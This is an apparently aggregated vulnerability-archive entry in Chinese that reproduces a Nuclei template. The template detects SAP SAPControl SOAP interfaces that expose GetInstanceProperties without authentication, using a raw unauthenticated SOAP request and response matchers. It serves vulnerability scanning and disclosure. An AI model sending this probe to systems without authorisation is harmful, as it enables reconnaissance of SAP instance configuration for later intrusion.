---
title: 'sap-getinstanceproperties-disclosure: SAPControl Webmethods - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SAPControl Webmethods
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-getinstanceproperties-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/l3jPgPcKm-ia5kDILmOvEgGDVOZzB8xQ90CCK9Fhex_x7ShEgSTpg_aR-V_0QahnG1EdA9wpfpcg4LVOcIoHToza-7-Ot6G6y5kspj6b90G_BWaPfLhO38w
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-webmethods-disclosure_28820
- https://s4e.io/tools/sapcontrol-webmethods-disclosure-detection-scanner
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://onapsis.com/blog/introducing-sap-management-console-concepts-and-general-considerations/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
---

# sap-getinstanceproperties-disclosure: SAPControl Webmethods - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l3jPgPcKm-ia5kDILmOvEgGDVOZzB8xQ90CCK9Fhex_x7ShEgSTpg_aR-V_0QahnG1EdA9wpfpcg4LVOcIoHToza-7-Ot6G6y5kspj6b90G_BWaPfLhO38w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SAPControl Webmethods
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the GetInstanceProperties method without requiring authentication.

## PoC

```yaml
id: sap-getinstanceproperties-disclosure

info:
  name: SAPControl Webmethods - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the GetInstanceProperties method without requiring authentication.
  reference:
    - https://community.sap.com/t5/technology-blog-posts-by-members/securing-the-sap-instance-agent-sap-start-service/ba-p/13486679
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362958690.html
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362959700.html
    - https://www.neteye-blog.com/2017/03/sap-monitoring-experiences-with-sapcontrol-and-check_sap_health/
    - https://redrays.io/blog/extended-security-settings-for-sapstartsrv-sap-security-note-1439348/
  metadata:
    max-request: 1
  tags: misconfig,sap,sapcontrol,soap,exposure

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:GetInstanceProperties xmlns:ns1="urn:SAPControl"/>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "GetInstancePropertiesResponse"
          - "<property>Webmethods</property>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220077e084e2eeac3e3ec64690ef5238db5189010b182abfcd1e71933b4b3d5515002210084dbabd5d42548a31a0b7ece62783035a0f4b632e3865afbd0d8d713b099df03:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-getinstanceproperties-disclosure-sapcontrol-webmethods-disclosure.yaml`](../../pocs/2026/2026_sap-getinstanceproperties-disclosure-sapcontrol-webmethods-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-getinstanceproperties-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-webmethods-disclosure_28820
- https://s4e.io/tools/sapcontrol-webmethods-disclosure-detection-scanner
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://onapsis.com/blog/introducing-sap-management-console-concepts-and-general-considerations/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
